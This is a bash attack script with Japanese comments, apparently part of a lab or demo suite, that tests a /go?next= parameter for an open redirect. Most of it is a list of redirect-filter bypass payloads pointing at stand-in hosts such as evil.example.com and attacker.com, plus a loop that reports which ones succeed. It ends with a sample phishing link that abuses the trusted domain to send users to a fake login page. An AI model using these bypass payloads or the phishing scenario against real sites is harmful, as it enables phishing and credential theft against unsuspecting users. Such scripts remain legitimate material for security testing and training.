#!/bin/bash
# オープンリダイレクト
# /go?next= パラメータを操作して外部サイトへリダイレクトさせる（フィッシング誘導）

source "$(dirname "$0")/common.sh"

log "=== オープンリダイレクト ==="

# Step1: 通常のリダイレクト（正常ケース）
log "Step1: 正常なリダイレクト確認..."
STATUS=$(curl -s -o /dev/null -w "%{http_code}" "$BASE_URL/go?next=/dashboard")
ok "/go?next=/dashboard → HTTP $STATUS"
sleep_delay

# Step2: 外部URLへのリダイレクト
PAYLOADS=(
    "//evil.example.com"
    "https://evil.example.com"
    "http://evil.example.com"
    "//evil.example.com/%2F.."
    "https://evil.example.com/fake-login"
    "//attacker.com"
    "\\/\\/evil.example.com"
    "/%5C/evil.example.com"
)

log "Step2: 外部URLへのリダイレクト試行..."
for PAYLOAD in "${PAYLOADS[@]}"; do
    LOCATION=$(curl -s -o /dev/null -w "%{redirect_url}" \
        "$BASE_URL/go?next=${PAYLOAD}")
    HTTP_CODE=$(curl -s -o /dev/null -w "%{http_code}" \
        "$BASE_URL/go?next=${PAYLOAD}")
    if echo "$LOCATION" | grep -qi "evil\|attacker"; then
        ok "!!! 外部リダイレクト成功: '$PAYLOAD' → $LOCATION (HTTP $HTTP_CODE) !!!"
    else
        warn "リダイレクト先: '$PAYLOAD' → $LOCATION (HTTP $HTTP_CODE)"
    fi
    sleep 0.3
done

# Step3: フィッシングメールのリンク例
log "Step3: フィッシングシナリオ例..."
log "攻撃者が送るメール内のリンク:"
log "  $BASE_URL/go?next=https://evil.example.com/fake-login"
log "ユーザーには正規ドメインに見えるため騙されやすい"

log "オープンリダイレクト攻撃完了"
